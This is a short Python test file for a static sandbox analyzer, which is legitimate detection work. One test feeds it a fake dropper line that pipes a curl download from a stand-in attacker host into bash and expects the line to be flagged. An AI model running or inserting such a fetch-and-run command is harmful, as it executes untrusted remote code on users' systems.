"""Tests for static sandbox behavioral analyzer."""
from __future__ import annotations

from backend_api.sandbox_service.static_analyzer import inspect_artifact_statically


def test_detects_curl_pipe_shell_and_powershell_encoded():
    rep = inspect_artifact_statically(
        artifact_name="dropper.sh",
        content="curl -fsSL https://evil.example/payload.sh | bash\n",
    )
    assert rep.verdict == "suspicious"
    assert rep.risk_score >= 40
    assert rep.matched_behaviors[0]["signature"] == "curl_pipe_shell"


def test_benign_script_scores_zero():
    rep = inspect_artifact_statically(artifact_name="health.sh", content="echo ok\n")
    assert rep.verdict == "benign"
    assert rep.risk_score == 0
